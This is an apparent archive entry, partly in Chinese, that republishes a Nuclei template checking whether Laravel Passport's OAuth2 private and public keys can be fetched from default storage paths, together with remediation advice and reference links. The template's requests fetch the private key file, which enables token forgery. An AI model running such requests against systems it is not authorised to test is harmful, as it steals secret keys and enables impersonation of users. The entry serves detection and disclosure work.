---
title: 'laravel-passport-keys-exposed: Laravel Passport - OAuth2 Keys Exposed'
cve: ''
severity: 高危
type: ''
vendor: laravel
product: Laravel Passport
published: '2026-06-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/laravel-passport-keys-exposed.yaml
biupoc_url: https://poc.biu.life/ti/DBdCmisI2-bxW_6FVIx0LvJH18i2CLSsGiGw3w9hSXAZW0W_oG5KA8I0BXce76XSFYTOhYZacmokryPL40Cum5qqVn2mIHzaTB_k7Q0_
references:
- https://pentest-tools.com/vulnerabilities-exploits/laravel-passport-oauth2-keys-exposed_29333
- https://s4e.io/tools/laravel-passport-oauth2-keys-exposed-detection-scanner
- https://stackoverflow.com/questions/76762212/league-oauth2-server-key-exposed-in-exception-message-when-passing-as-a-string-a
- https://nvd.nist.gov/vuln/detail/CVE-2026-39976
- https://laracasts.com/discuss/channels/laravel/changing-compromised-publicprivate-keys-of-laravel-passport
- https://github.com/brefphp/bref/issues/1667
- https://community.fly.io/t/unable-to-read-oauth-public-key-for-passport-laravel-app/15684
- https://artisan.page/11.x/passportkeys
- https://artisan.page/13.x/passportkeys
- https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis
---

# laravel-passport-keys-exposed: Laravel Passport - OAuth2 Keys Exposed

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DBdCmisI2-bxW_6FVIx0LvJH18i2CLSsGiGw3w9hSXAZW0W_oG5KA8I0BXce76XSFYTOhYZacmokryPL40Cum5qqVn2mIHzaTB_k7Q0_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Laravel Passport
- **收录日期**：2026-06-17
- **PoC 状态**：Public

## 描述

Laravel Passport OAuth2 RSA private or public keys are publicly accessible at default storage paths. Exposed private keys allow attackers to forge OAuth2 access tokens and impersonate any user.

## PoC

```yaml
id: laravel-passport-keys-exposed

info:
  name: Laravel Passport - OAuth2 Keys Exposed
  author: moamenbasel
  severity: high
  description: |
    Laravel Passport OAuth2 RSA private or public keys are publicly accessible at default storage paths. Exposed private keys allow attackers to forge OAuth2 access tokens and impersonate any user.
  remediation: |
    Ensure the storage directory is not publicly accessible. Move Passport keys outside the web root or configure the web server to deny access to the storage directory.
  reference:
    - https://laravel.com/docs/10.x/passport#installation
  metadata:
    verified: true
    max-request: 2
  tags: laravel,passport,oauth,exposure,keys

http:
  - method: GET
    path:
      - "{{BaseURL}}/storage/oauth-private.key"
      - "{{BaseURL}}/storage/oauth-public.key"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "-----BEGIN RSA PRIVATE KEY-----"
          - "-----BEGIN PUBLIC KEY-----"
        condition: or

      - type: word
        part: body
        words:
          - "<html"
          - "<!DOCTYPE"
        negative: true

      - type: status
        status:
          - 200
# digest: 490a0046304402207015db543a53bc4a6cf47020c99acd39b27cb3ca1e56876360c7fe2f12022a320220588250086548f097d18559687a5abde278de3ea6a3c927a4d5a594cc02d8192a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_laravel-passport-keys-exposed-laravel-passport-oauth2-keys-exposed.yaml`](../../pocs/2026/2026_laravel-passport-keys-exposed-laravel-passport-oauth2-keys-exposed.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/laravel-passport-keys-exposed.yaml
- https://pentest-tools.com/vulnerabilities-exploits/laravel-passport-oauth2-keys-exposed_29333
- https://s4e.io/tools/laravel-passport-oauth2-keys-exposed-detection-scanner
- https://stackoverflow.com/questions/76762212/league-oauth2-server-key-exposed-in-exception-message-when-passing-as-a-string-a
- https://nvd.nist.gov/vuln/detail/CVE-2026-39976
- https://laracasts.com/discuss/channels/laravel/changing-compromised-publicprivate-keys-of-laravel-passport
- https://github.com/brefphp/bref/issues/1667
- https://community.fly.io/t/unable-to-read-oauth-public-key-for-passport-laravel-app/15684
- https://artisan.page/11.x/passportkeys
- https://artisan.page/13.x/passportkeys
- https://www.synacktiv.com/en/publications/laravel-appkey-leakage-analysis
